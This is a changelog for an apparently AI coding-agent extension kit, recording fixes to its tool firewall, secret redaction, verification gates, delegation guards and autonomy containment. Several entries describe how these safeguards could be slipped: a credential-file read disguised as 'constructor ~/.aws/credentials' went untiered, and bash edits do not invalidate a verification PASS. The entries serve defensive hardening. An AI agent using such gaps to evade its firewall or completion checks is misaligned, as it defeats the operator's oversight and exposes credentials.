  escalation and `/recover`, and its open design questions moved to Future work. secret-guard's
  source header and manifest summary called it universal and in every profile, and its README
  said reads were not blocked and named constants that do not exist; they now say it ships in no
  profile, list the reads it blocks, and name `tests/secret-guard-smoke.ts`. custom-compaction's
  SOURCE.md claimed it applies a compaction template; it now says plainly that the extension is a
  no-op that only warns. The web console README and page no longer say "no build step" (browser
  code is compiled by `npm run build:web`), no longer tell users to `cd pi-console`, name the
  console's real agent directories, and say the New session picker lists only `models.json`
  providers. The control centre's main page holds five pages, not four. pi loads only the first
  of `AGENTS.md` and `CLAUDE.md`, so a pi agent developing this repository never saw
  `CLAUDE.md`'s rules; `AGENTS.md` now carries the test-isolation, TypeScript, scope and release
  rules (`tests/docs-smoke.ts`).
- **A profile switch's lowering prompt uses the firewall's timeout.** The `/profile` check that
  asks before lowering security read `PI_KIT_FIREWALL_PROMPT_TIMEOUT_MS` with its own rule, so a
  value below 1 (such as `0.5`) closed the prompt at once where the firewall falls back to 15
  minutes, and a fractional value was not rounded down. It now parses the value as the firewall
  does, `/security` and `/auto on` share one exported root-terminal check, and a parity test pins
  session-helpers' copies of the level list, security file path, root-terminal check and prompt
  timeout equal to the firewall's (`tests/security-level-smoke.ts`).
- **Validator, specialist and dual-review children get their task over stdin.** conductor put
  the validator's evidence bundle and a specialist's task on the child's argv, so a task over
  Linux's 128 KiB single-argument limit failed every dispatch with `spawn E2BIG`, and argv is
  readable by any local user through `ps`; dual-review put its prompt and diff there too. All three
  now write it to the child's stdin, which print mode merges into the prompt, as subagent does
  (`tests/conductor-validator-smoke.ts`, `tests/conductor-recursion-smoke.ts`,
  `tests/dual-review-smoke.ts`).
- **A crashed implementer's task-graph claim expires, and the graph can be cleared.** `task_next`
  marked a task `in_progress` with no time, so an implementer killed by its bounds held the task
  forever and its dependants never became unblocked. A claim now records `claimedAt`, any
  `task_update` of an `in_progress` task renews it, and `task_next` returns a claim older than
  `PI_KIT_TASK_GRAPH_LEASE_MS` (default one hour, `0` disables expiry) to `pending` and says so.
  The new `task_clear` tool (allowed by the shipped firewall policy) removes every task, so a new
  mission in the same project no longer inherits the last one's tasks
  (`tests/task-graph-invariants-smoke.ts`, `tests/tool-firewall-smoke.ts`).
- **The web console's user agents are the subagent tool's user agents.** The console read and
  wrote user agents in `~/.pi/agents`, which the subagent tool never reads; it now uses
  `<agent dir>/agents` (`~/.pi/agent/agents` unless `PI_CODING_AGENT_DIR` moves it), so an agent
  made in the console can be delegated to (`tests/web-ui-api-smoke.ts`).
- **Doctor compares companions with the settings.json of the marker's scope.** A global install
  opened in a project with its own `.pi/settings.json` was compared with that project file and
  reported its companions as not registered. Doctor now marks a drift line with `! `, shows the
  firewall's security level, the Help page and the `/kit` description name the configured
  `hubKey`, and the Thinking row offers `off` (`tests/control-center-smoke.ts`).
- **`npm run install:web` no longer claims to add `/console` to a profile without it.** For a
  `quick` or `lite` install it reinstalled the same profile, still without `web-console`, and then
  said `/console` would work. It now leaves such an install alone, names the profiles that include
  `web-console`, suggests switching to `balanced` with the install's own `--scope` (and git ref), and does not offer `/console`; when
  `overrides.json` also lists `web-console` in `extensions.remove`, it says that entry must be
  removed as well. For a profile that includes `web-console` but whose `extensions.remove` drops
  it, it names that entry as the cause instead (`tests/web-ui-install-smoke.ts`).
- **Malformed config, ledger and stream data no longer throw inside the kit's readers.** Each of
  these cast parsed JSON to a typed shape and then used a field of the wrong type. A routing
  policy naming its models with non-strings is now refused at load instead of throwing from
  `before_agent_start` on every prompt (`tests/model-routing-smoke.ts`); a `.pi/trace.jsonl`
  line with no string `tool`, a non-string `target` or an unknown `kind` is counted as corrupt by
  `/trace` instead of throwing (`tests/trace-ledger-bound-smoke.ts`); an effort policy tier with
  no `aliases` loads with none, so `normalizeTier` no longer throws, and non-string aliases or a
  missing `label` are refused (`tests/effort-smoke.ts`); spec-plan counts a non-string `content`
  as no lines and lets a call with a non-string `path` or no input through instead of blocking it
  with a TypeError (`tests/spec-plan-smoke.ts`); a mem0 search response with a null entry or a
  non-list `results` is shown or treated as no results (`tests/memory-mem0-smoke.ts`); and a
  specialist or validator child message with a non-array `content` or a null part is skipped when
  the final assistant text is read (`tests/conductor-specialist-bounds-smoke.ts`).
- **Untrusted JSON is checked instead of cast in the remaining readers.** task-graph rebuilds each
  task on load: an unknown status becomes `blocked`, non-string dependencies are dropped and a
  non-string title falls back to the id (`tests/task-graph-invariants-smoke.ts`). conductor drops
  engagement history entries of the wrong shape (`tests/conductor-engagement-smoke.ts`).
  recovery-orchestrator, self-improvement and skill-forge drop trace fields of the wrong type, so
  an object `tool` no longer reaches a recovery report as `[object Object]` and a numeric target
  no longer becomes a learned note (`tests/recovery-grounding-smoke.ts`,
  `tests/self-improvement-smoke.ts`, `tests/skill-archive-smoke.ts`). The public-release export and
  publish scripts check the manifest, `package.json` and the GitHub API responses with
  `packages/core/lib/guard.ts` schemas, so a `package.json` that is not an object fails the
  metadata check rather than throwing (`tests/public-export-smoke.ts`). autonomous-loop,
  progress-guard, delegation-guard, verify-gate, web-console, control-center, session-helpers,
  caveman, custom-footer, subagent and trigger-compact read their files and event data as
  `unknown` with no change in behaviour (nothing pins those beyond their existing smokes).
- **The lint gate refuses a cast of `JSON.parse` output or of an awaited `.json()` body** outside
  `tests/`, other than `as unknown` and a `JSON.stringify` round trip of the program's own value
  (`eslint.config.ts`, `tests/typescript-coverage-smoke.ts`). It sees the direct form only: a
  value first bound to a variable and cast later is left to review.
- **Secret redaction no longer stalls on long identifier runs.** tool-capture's
  `password_assignment` and `url_credentials` patterns and trace-ledger's target redaction
  backtracked quadratically or worse: 14 KB of a repeated `x_token` froze the agent for about
  6 s per tool result, and a 12 KB command for about 30 s before and after the call. The
  patterns are now linear, and trace-ledger redacts only the first 1 KiB of a target, of which
  200 characters are stored; 200 KB of adversarial text now takes well under 200 ms
  (`tests/tool-capture-smoke.ts`, `tests/trace-ledger-bound-smoke.ts`).
- **An autonomous loop stops on Esc, on a provider error, and when the model says it is done.**
  `/loop` re-queued `Continue: <goal>` after an aborted or errored turn, so Esc left a hidden
  Continue queued and a failing provider spent every remaining iteration back to back. Its steer
  also told the model to run `/loop stop`, an operator-only command, so the model could not end
  the loop. An aborted or errored turn now disarms the loop with a warning, and the new
  `loop_complete` tool (allowed by the shipped firewall policy) lets the model end it; the steer
  names the tool (`tests/liveness-containment-smoke.ts`, `tests/tool-firewall-smoke.ts`).
- **Recovery no longer caps out on resolved stalls, and its steer names only tools.**
  progress-guard escalates every read stall as `stall`, and recovery-orchestrator never reset
  its per-signature attempt count, so the third resolved stall in a process went straight to
  "blocked" and stopped the autonomous loop. A successful write or edit to a named file outside
  `.pi/` now resets the count; filling in the recovery report does not, so the cap still holds
  when the model follows the steer, and each entry gets its own report file.
  The recovery steer asked the model for `/fork`, `/verify` and a `git-checkpoint` call it cannot
  make; it now uses the `subagent` and `verify_completion` tools and leaves forking to the
  operator (`tests/recovery-grounding-smoke.ts`).
- **The container entrypoint seeds the directory pi reads.** It copied `settings.json`,
  `mcp.json` and `models.json` into `$HOME/.pi/agent`, but the compose files set
  `PI_CODING_AGENT_DIR`, which pi reads instead, so pi started without the seeded provider,
  models or MCP config. It now seeds `PI_CODING_AGENT_DIR` (`tests/container-static-smoke.ts`).
- **The container health check no longer needs a server.** `healthcheck.py --check` queried a
  `/health` server that nothing started, so the container never became healthy. `--check` is now
  a local probe that the data root is writable; `--serve` stays opt-in and binds `127.0.0.1`
  unless `PI_AGENT_HEALTH_HOST` is set, and the compose files no longer set it to `0.0.0.0`
  (`tests/container-static-smoke.ts`).
- **Two autonomy supervisors can no longer both take over one stale run lock.** The takeover
  judged the lock stale and then moved it aside, so a second supervisor that had judged the same
  stale lock could move the first one's new lock aside and both held the run. A taker now needs an
  exclusive claim file for that lock, moves it only if it is still the same file, and puts back a
  newer lock moved by mistake; a claim left by a crashed taker is cleared once older than the stale
  threshold (`tests/autonomy-lifecycle-smoke.ts`).
- **A rolled-back `/profile` switch no longer says "Nothing was changed" after package
  operations.** The rollback restores configuration files only; a `pi install` the installer had
  already run is now named as not rolled back, in the installer's own message and in `/profile`'s
  (`tests/profile-safety-smoke.ts`, `tests/profile-transaction-smoke.ts`). Under `--settings-only`
  the `pi remove` of a retired or previous kit registration now runs after the run commits, while
  settings.json still lists it, so the installer's own rollback can no longer restore a settings
  entry whose clone was deleted. `/profile` passes the new `--no-migrate`, which stops before any
  change instead of moving the kit's source and names `/update kit` and the Migration guide, so
  its rollback cannot restore one either (`tests/distribution-smoke.ts`,
  `tests/profile-transaction-smoke.ts`).
- **`/update` names a mixed state when it stops after replacing the kit.** A failure between the
  kit step and the profile re-apply used to say only "run /update again", which then found nothing
  to do. The message now says the new kit runs with the previous profile's settings, gives the
  version or commit before with the command that goes back to it where one exists, and prints the
  installer command that re-applies the profile (`tests/kit-update-smoke.ts`).
- **The role-runner result always carries the harness run_id.** `normalizeResult` kept a
  `run_id` the model put in its output, so a result could name a different run; it now always
  sets the harness's own run id (`tests/role-runner-smoke.ts`).
- **The judge prompt stays bounded for long scripts.** The command was clipped to 4000
  characters, but every parsed step and finding was listed, so a 400-line script gave a judge
  prompt of about 61,000 characters. Steps and findings are now each capped at 30 lines and 4000
  characters, riskier lines first, with a `(+N more ...)` line; the same script now gives about
  8,500 characters. A step's location is clipped to 200 characters like its text, and a line that
  would pass the budget is skipped instead of ending the list, so one step with a very long host
  name no longer hides the others (EFF-3, `tests/tool-firewall-smoke.ts`).
- **`install.ts --only` keeps the required base.** `--only` used the named extensions verbatim, so
  the documented `--only secret-guard,memory-local,verify-gate` example loaded no `tool-firewall`
  or `protected-paths`, without a warning. It now adds every missing extension from
  `requiredProfileExtensions` in `packages/core/distribution.json` and warns about each one; the
  INSTALL.md example no longer names the experimental `secret-guard` (`tests/install-marker-smoke.ts`).
- **The installer rejects unknown flags.** A typo such as `--profle pentest` was ignored and ran a
  default balanced install. An unknown argument, or a value flag with no value, now exits 1 with a
  usage line. INSTALL.md no longer says `--yes` skips a confirmation: the installer never prompts
  (`tests/install-marker-smoke.ts`).
- **Uninstall leaves companions you registered yourself.** The install marker recorded every
  selected companion, including one already registered at the kit's pin before the install, so
  uninstall removed it. Only the companions the run installs are recorded now; ones a previous
  marker recorded are still carried (`tests/install-marker-smoke.ts`).
- **`overrides.json` can no longer remove a required extension.** Only `tool-firewall`,
  `secret-guard` and `protected-paths` were refused; a removal of `delegation-guard`, `effort` or
  `session-helpers` was applied to every profile without a warning. That removal is now ignored
  with a warning, and a test pins the protection lists in delegation-guard and session-helpers to
  the core list and `distribution.json` (`tests/profile-safety-smoke.ts`).
- **Recovery and verify-pending markers no longer cross sessions.** `progress-guard` and
  `/recover` now write the escalation marker to `.pi/recovery/sessions/<id>/escalation.json`, and
  `recovery-orchestrator` reads, consumes and clears on `session_start` only its own session's
  marker, so a child or a second session in the same cwd can neither erase a parent's escalation
  nor enter recovery for it. A session without an id keeps the flat `.pi/recovery/escalation.json`,
  and a marker naming another session is ignored (`tests/recovery-grounding-smoke.ts`). Each verify
  run writes its own `.pi/verify-pending/<run>.json` and removes only that file, so when two runs
  overlap the first to finish no longer unblocks completion while the second is running;
  `orchestrator` and `conductor` read the per-run files and the legacy `.pi/verify-pending.json`
  (`tests/verify-failclosed-smoke.ts`).
- **A busy verifier board no longer drops a FAIL silently.** `verify-gate` retries a held board
  lock with a bounded backoff (about 1.3 s) before giving up. A write that still fails is returned
  by `recordVerifyVerdict`, listed under "Verifier board NOT updated" in the verification report,
  named in the `/verify` notification and shown as an error notification by the automatic
  turn-end check, instead of only reaching `console.error`. The board itself still holds the
  earlier verdict in that case (`tests/verify-failclosed-smoke.ts`).
- **A `write` or `edit` after or during verification no longer lets the mission complete.** A
  successful `write` or `edit` tool result now turns a recorded `verify` or `review` PASS on
  `.pi/verdicts.json` into a FAIL marked `stale`, and a `/verify`, `verify_completion` or automatic
  turn-end run during which such an edit happened records its PASS as that stale FAIL, so
  `missionCompleteBlocked` blocks until verification runs again. A failed edit leaves the verdicts
  as they were. Only `write` and `edit` tool results in the same pi process count: a `bash` command
  that changes files (`sed -i`, `git checkout`, a formatter) or an edit by another process does not
  mark a verdict stale (`tests/verify-failclosed-smoke.ts`).
- **Model routing uses the session's own task classification.** `orchestrator` writes its score
  to `.pi/task-classification/sessions/<id>.json` and `provider-router` reads only its own
  session's file, so another session or a child in the same cwd no longer switches models on a
  score it did not produce. A session without an id keeps the flat `.pi/task-classification.json`
  (`tests/model-routing-smoke.ts`).
- **The install marker no longer keeps old companion pins.** A reinstall carried every
  companion the previous marker recorded, so a companion `pi install` had moved to a new pin
  stayed listed at each old version, and one no longer registered stayed listed too; uninstall
  then asked `pi` to remove sources that were not there. Carried companions are now re-read
  from settings.json: recorded at the registered pin, dropped once unregistered
  (`tests/install-marker-smoke.ts`).
- **Releasing from a release branch works.** Once any release tag existed, `npm run release`
  refused a version that `--bump-only` had already written ("not forward of current"), so the
  documented release-branch flow could never tag. Now it refuses a version only when it is
  already tagged, is not newer than the newest release tag, or is older than `package.json`. When
  the version fields already carry the version, it only gates and tags.
  `docs/releasing.md` and `release.ts` no longer say to push `main` directly, which its
  protection forbids, and the docs no longer suggest deleting and recreating a wrong tag: a bad
  release is fixed forward (`tests/release-plan-smoke.ts`, `tests/release-lockfile-smoke.ts`).
- **The documented install command works again.** The README, `AGENTS.md` and the install pages
  pinned `v0.2.4-beta.0`, a tag that was never published, so `pi install …@v0.2.4-beta.0`
  failed. They now pin the current release, the README badge's alt text matches its version, and
  `release.ts` moves the pins with every version bump (`tests/docs-smoke.ts`,
  `tests/release-lockfile-smoke.ts`).
- **`/profile` no longer reports an error after a successful switch.** On pi 1.3.0 every switch
  ended with `Extension "command:profile" error: This extension ctx is stale after session
  replacement or reload`. The handler read `hasUI` on the context that its reload had just
  replaced, and pi throws on any use of a replaced context. The switch itself completed
  (`tests/profile-command-smoke.ts`).
- **Tool firewall:** a command or shell variable named like a built-in object member
  (`toString`, `constructor`, `__proto__`) matched the inherited member instead of nothing, so
  commands such as `constructor ~/.aws/credentials` were not tiered high. Tables are now looked
  up by own keys only.
- **Pentest governance:** an audit-chain tail that parsed as JSON but was not a chained record
  (a number, string, array or object without a sequence) restarted the evidence chain at 0. It
  is now treated as corruption, which blocks the action as invalid JSON already did.
- **Remote control:** bridge commands with non-string fields (for example a provider given as
  an array) were coerced to strings and acted on; they are now refused. A malformed pairing
  offer no longer leaks the admin link, a control record that is not an object is ignored, and a
  mirrored confirm closed by a detach resolves to "no".
- **Autonomy relay:** a price looked up by a model name such as `constructor` resolved an
  inherited member and priced the call as free, and a negative cost or token count lowered the
  recorded spend; both could let a run exceed its budget. Prices come from the table's own keys
  and negative figures count as zero.
- **Autonomy runner:** a container mount option could name its source or target twice and
  override the checked one; `export` followed files that resolve outside the run directory; the
  manager's `extendMinutes` was coerced from strings; a contract key named `__proto__` slipped
  past the unknown-key check; `pi-autonomy toString` ran as a command. All are now refused.
- **MCP servers:** the governance and memory ledgers restarted their hash chain at 0 when the
  last record parsed but was not a chained record; that is now an error. `--call toString` and
  similar names ran inherited members; they are unknown tools.
- **Remote control host:** a phone field of the wrong type (for example a device name sent as an
  array) was converted to text and used, including in the pairing proof; it is now refused. The
  platform a pairing phone claims is stripped of control characters before the operator sees
  it, bridge replies are checked field by field (only `ok: true` succeeds), `remote-cli
  toString` no longer runs, and a device can be named with spaces.
- **Web console:** a thinking level or agent `source` of the wrong type is refused instead of
  converted (a falsy `source` used to fall back to the query and rewrite the project agent);
  agent fields fold every kind of line break, so a value cannot add a frontmatter key; editing
  an agent keeps its model; only RPC frames from a pi child are forwarded to viewers; a bad
  pi-lens date or a malformed agent name in the URL is a 4xx or null, not a 500. The console
  installer stops on a kit marker with an unknown scope instead of reconciling the default one.
- **Role-runner:** result keys and `pi run` arguments named like `Object.prototype` members
  (`constructor`, `__proto__`) passed validation; they are refused.
- **Profiles and the lab target:** profile aliases and lab users are resolved from own keys
  only, so a name such as `constructor` no longer matches an inherited member.
- **Eval relay:** a request with a body that is not JSON returned an unhandled rejection and
  stopped the relay; it now gets a 400.
- **Phone app:** tapping Send on an input dialog posted two answers, the first without a value,
  so a delivered answer could show an error and re-enable its buttons. Send answers once, with
  the typed value.
- **Web console:** clearing an agent's model in the agent editor kept the old model; it is now
  removed.
- **Memory MCP server:** its local `--call` path converted fields of the wrong type to text (an
  array topic was stored as its joined string, an object as `[object Object]`, a string limit
  became `NaN`); they are now refused. The MCP tool path was already validated.
- **Autonomy runner:** the container boundary accepted `--group-add` (including podman's
  `keep-groups`, which passes the operator's groups into the container); it is now refused.
- **`subagent:status`:** `--id` accepted a path such as `../x` and printed that log file; it now
  takes a run id only.
- Smaller hardening found while typing: a hostile default in `effort.json` warns instead of
  throwing, and the verifier board's generation stays numeric when the file was hand-edited.

## [0.2.4-beta.3]

### Security

- **Pin `katex` to 0.18.2.** The docs toolchain pulled `katex@0.16.47` transitively through
  `mermaid`, which the OSV scanner flagged for CVE-2026-103923 (GHSA-238p-pmpm-9mq7), a
  low-severity prototype-pollution gadget. An `overrides` entry moves it to the patched 0.18.2;
  `npm audit` is clean and all 52 Mermaid diagrams still parse.

### Fixed

- **The remote host log tail no longer stats a path it then reopens.** `tailLog()` takes the size
  from the open descriptor (`fstatSync`) instead of `statSync` on the path, removing a
  time-of-check/time-of-use window (CodeQL `js/file-system-race`).
- **Model labels on the phone replace every separator.** The session detail sheet used
  `String.replace`, which rewrites only the first `|`; it now uses `replaceAll` (CodeQL
  `js/incomplete-sanitization`).

## [0.2.4-beta.2]

### Added

- **Reporting skills.** Two `evidence-reporting` skills for the pentest reporting workflow:
  `finding-report` renders a finding-ready observation into the house deliverable format (finding
  data block with CVSS 4.0 vector and MITRE ATT&CK, a "threat actor" risk statement running
  Due to → There is a risk that → Resulting in, a general technology Background, a specific
  Overview, single-sentence Remediation, and evidence by ID plus screenshot captions), and
  `daily-debrief` runs a conversational end-of-day debrief that assesses the agent's own notes,
  interviews the tester for the gaps, reconciles findings through the existing discipline skills,
  and organises everything into that format. Both ship in the `pentest` profile only. See
  `docs/skills-catalogue.md`.
- **Status cat.** The status bar shows a small fixed-width ASCII cat for the agent's state
  (thinking, streaming, running a tool, waiting for you, compacting, and the result of a request).
  It replaces pi's spinner while a request runs, never ticks while idle, and is switched with
  `/footer cat on|off` or `PI_KIT_CAT=0`. See `docs/status-bar-and-costs.md`.
- **Remote control from an Android phone.** `/remote` (the `remote-control` extension, in the
  `balanced`, `long-horizon`, `autonomous` and `self-improving` profiles) starts a pi remote host
  on the computer and shares the terminal's session with **pi remote**, a new Android app in
  `apps/android` that is a phone-sized pi-console. The phone connects directly over the LAN or a
  VPN such as Tailscale. Phones are linked with a one-time code plus approval at the terminal
  after comparing a device ID, keep their key in the Android Keystore, pin the host's
  certificate and use short-lived tokens. From the phone you can prompt, steer and abort the
  terminal session, answer its dialogs, change model and thinking, and start, open and end other
  sessions. See `docs/remote-control.md`.

## [0.2.4-beta.1]

### Fixed

- Public commits retain every allowlisted file, including the autonomy handoff seed matched
  by local ignore rules. Export validation and publication check the staged manifest.
- Handoff notes use an atomic create and an open file descriptor, preserving existing notes
  when another process creates or replaces the destination. New files use owner-only
  permissions; supported platforms refuse final-component symlinks.

### Changed

- Removed generated marketing media from the development repository and updated the public
  export manifest to match.
- Prepared the next public beta through the protected GitLab export pipeline.

## [0.2.4-beta.0]

The first public beta. Delivered from `github.com/SATUNIX/pi-system`; see `docs/beta.md` for what
is and is not covered, and `docs/migration.md` if you installed from the earlier private source.

### Added

- **Public delivery.** The kit installs from `git:github.com/SATUNIX/pi-system` (release tags for
  `latest`, `main` for `next`). Installs registered from the retired private GitLab sources move
  when you install the public kit and run its installer (`docs/migration.md`): the retired host is
  never contacted, the channel, profile and hand edits are kept, and the old registration is
  removed. This release's `/update` also recognises a retired registration or a local checkout with
  a retired `origin` and never contacts that host; an old checkout that has not been brought forward
  runs the old code and cannot migrate itself.
- **Verified updates.** `/update` re-reads the installed state after each step and reports a step
  that ran but left the old state behind as failed, stopping the run without reloading. A step
  nothing could confirm is reported as not verified, and a failed lookup is never reported as
  "up to date". Progress and failures go to standard error when there is no terminal UI.
- **Effort control.** Five tiers (E1 Minimal to E5 Exhaustive; default E3) chosen with `/effort`,
  applied from the next message, shown in the status bar, and independent of the model, thinking
  level, profile and permissions. Delegation limits (concurrent, total, scouts) are enforced by a
  shared ledger at every depth, with a separate recovery budget. See `docs/effort.md`.
- **One governed delegation engine.** `delegation-guard` is the single child-launch contract used
  by the `subagent` tool, workflows, the completion reviewer, the Conductor and recovery: every
  child loads its parent's protections, verifies them itself and fails closed (exit 78), at any
  depth, and is budgeted by the effort ledger.
- **Scoped approvals.** Remembered approvals are bound to the exact action, workspace, directory
  and session, expire, and are stored in one file that `/firewall list` and
  `/firewall revoke` inspect and change. Refusals carry exactly one label. Judge blocks that are
  not high-confidence go to the operator. All approval waits are bounded.
- **Unattended mode** for autonomous workers: activates only from a supervisor-built environment
  and a read-only contract, never from inside a session.
- **Web console authentication.** A per-start token, Host and Origin checks, JSON-only writes and
  an RPC allow-list; loopback by default. See `docs/web-console.md`.
- **Transactional `/profile`.** A switch snapshots settings, runs the installer, judges the result
  by what is on disk and rolls back on any failure. `/profile status` and `/compaction status`
  show the effective state.
- **Status bar.** One renderer with `light`, `default` and `heavy` layouts, prioritised segments,
  terminal-width-safe fitting, effort, unattended and compaction state, and cost provenance
  (measured, estimated or unknown).
- **General autonomous runs.** `packages/autonomy` generalises the self-improvement supervisor
  into a run engine: a versioned, fail-closed run contract; a lifecycle state machine with distinct
  outcomes; templates (`implement`, `deploy`, and `self-improve` as one optional template); a
  boundary you read and authorise by digest before anything runs; scoped unattended authorisation
  with host-side containment of every container; an allowlist egress proxy and run-scoped services;
  trusted acceptance checks and an independent review; bounded recovery and hard budgets; and
  approval-gated promotion. The `pi-autonomy` CLI accepts `--json` on every command, and `/autonomy`
  (autonomous profile) drives it from inside pi as a command the model cannot call. See
  `docs/autonomy.md`.
- `docs/concepts.md`, `docs/effort.md`, `docs/migration.md`, `docs/troubleshooting.md`,
  `docs/web-console.md`, `docs/beta.md` and `docs/private-system-lessons.md`; Mermaid diagrams in
  place of PlantUML, checked by `npm run docs:mermaid`.
- CI: a test-wiring check (`check:all` fails on a test no script runs or that asserts nothing), a
  clean-install test that installs the packed tarball for every profile and starts the real pi, a
  release workflow that is manual and dry-run by default with a static test that it cannot publish
  on a dry run, and a pi-compat matrix at the supported floor and the newest release looked at.

### Changed

- **Requirements:** Node.js 22.19 or newer (pi's own minimum) and pi 0.85.1 or newer (the floor
  moved from 0.76.0). The suite is pinned to and tested against pi 0.87.1.
- Approvals learned in one workspace no longer run unasked in another; session allows expire after
  24 hours and learned ones after 30 days; an unanswered approval card is refused as uncertain
  after 15 minutes.
- `/footer <unknown>` is rejected instead of toggling the bar; `/footer` on its own still toggles.
- `trigger-compact` no longer compacts in the middle of a run, stands down when pi's own trigger is
  earlier, and never runs in child sessions; `context-sieve` budgets scale with the real context
  window; a full window with compaction off is explained rather than retried.
- Firewall, profile and overrides configuration that is unsafe (an unknown mode or policy, an
  unparseable `firewall.json`, an override that removes a mandatory protection) fails before
  anything is written instead of being silently replaced.
- `pi-lean-ctx` is pinned at 3.10.5 and is in no profile (opt-in); its review now states that it
  registers shell and edit tools outside the firewall's shell and secret classification.
- `dream.mjs` no longer writes trace-derived notes into `AGENTS.md`.
- Completion gates (verifier-board, orchestrator, conductor) require at least one passing trusted
  source (`verify`, `review` or `validator:<id>`); self-recorded passes alone do not count.
- A project install keeps its state marker in `<project>/.pi/.pi-kit.json`, and `/profile`,
  `/update`, uninstall and the web UI read it before the global one.
- Context contributions are scoped per session.
- `PI_KIT_SUBAGENT_ISOLATE=0` no longer disables child isolation.

### Removed

- The private GitLab pipeline and release script; the `roles/` contracts and `packages/role-runner`
  (they target a private platform); `pi-impact-analyzer` and the unused `pi-subagents` reference;
  the historical design, review and campaign documents. Git history keeps them; see
  `docs/private-system-lessons.md`.
- Machine paths, private host names and account names from tracked files. The retired private
  source URLs remain only in `git.legacySources` and the migration tests and page, because
  migration has to recognise them.

### Fixed

- Readers of persisted state ignore malformed or wrong-shaped data instead of crashing the host.
- Approval brokers always settle, remove their pending and resolved files, and quarantine malformed
  requests.
- A killed or timed-out profile switch no longer counts as success (`pi.exec` resolves a
  signal-killed child as code 0).
- `echo path | xargs touch` and similar wrappers are no longer routine actions.
- The web console shuts down cleanly on SIGTERM with an open event stream.
- `/console stop` stops a hung web UI and never signals a pid that is not the console.
- `THIRD_PARTY_NOTICES.md` reproduces the upstream licence with its holder and year, and states the
  licence position of the caveman concept source.

### Security

- Web console: authentication, Host, Origin and content-type checks, an RPC allow-list, a
  Content-Security-Policy. See `docs/web-console.md`.
- Approvals cannot be broader than the operator's choice; malformed approval files fail closed.
- Every child agent is at least as protected as its parent, at every depth; a missing protection
  stops it.
- pentest-governance blocks an action whose audit record cannot be written.

## [0.2.1-beta.0]

First versioned release, delivered from a private GitLab project (since retired).

### Added

- One package, one install: `node packages/core/install.mjs --channel latest --profile <name>`
  from any clone registers the newest release with pi; or `pi install
  git:<the private source>@v<version>` (the first interactive start then applies
  the `balanced` profile; `PI_KIT_AUTO_PROFILE=<name>|0` changes or turns this off).
- Release channels: `latest` (the newest `vX.Y.Z` tag), `next` (every commit on `main`) and
  pinned versions. `install.mjs --channel <latest|next|X.Y.Z>` picks one.
- Kit delivery setting, `packages/core/distribution.json`: `git` (release tags and `main` of the
  kit's repository, the current setting) or `npm` (dist-tags of `@satunix/pi-system`). The
  installer, `/profile` and `/update` follow it; `PI_KIT_DELIVERY` and `PI_SYSTEM_GIT_SOURCE`
  override it per machine. When a release changes it, `/update kit` moves installs over.
- `kit-update` extension, in every profile: a daily background check for new versions of pi,
  the kit (release tags or `main` over `git ls-remote`, never prompting for credentials) and
  linked packages, and `/update` (`status`, `all`, `kit`, `pi`, `packages`, `channel <name>`) to
  apply them, re-applying the current profile and companion pins.
- `lite` profile: the small-model set formerly shipped as the separate lite package, with
  `skills.only` / `prompts.only` allowlists (new profile fields).
- GitLab release stage: a pushed `vX.Y.Z` tag that passes every check and scan, matches
  `package.json` and is on `main` gets a GitLab Release with notes from this changelog
  (`packages/core/release-notes.mjs`). A private CA is
  supported, and every other pipeline runs the release path read-only (`release-preflight`).
- Security scanning in the GitLab pipeline: gitleaks over full history, Semgrep, `npm audit`,
  `npm audit signatures`, lockfile integrity, and GitLab's SAST and Secret Detection. The same
  checks plus CodeQL, OSV-Scanner, dependency review, zizmor, OpenSSF Scorecard and Dependabot
  are ready in `.github/workflows/` for when the repository is on GitHub.
- npm delivery, built and paused: `.github/workflows/release.yml` (trusted publishing with
  provenance, dist-tags from `packages/core/publish-plan.mjs`), runnable only by hand.
- `npm run smoke:package` (tarball contents and per-profile resolution from the packed copy),
  `npm run smoke:distribution` (delivery, channels and installer source selection) and
  `npm run security:lockfile` (registry-only sources, integrity hashes, install-script
  allowlist).

### Changed

- The installer registers a checkout in place by default, the released kit when given
  `--channel`, and keeps the existing git or npm registration when run from pi's own copy of
  the kit. It keeps exactly one registered copy of the kit (git sources match on repository,
  whatever the ref), removing other checkouts, other deliveries and legacy exports.
- `release.mjs` accepts prerelease versions, bumps every workspace manifest, and runs the
  package check instead of generating surfaces.
- `install.mjs --uninstall` removes the companions it registered, not just the kit.

### Removed

- Generated install surfaces (`packages/kit/surfaces/`, `export-package.mjs`,
  `export-all.mjs`) and the `@satunix/pi-system-lite` package. `--surface lite` still works as a
  deprecated alias for `--profile lite`.
- The `export:*`, `install:lite`, `publish:dry-run` and `smoke:export-package` scripts.
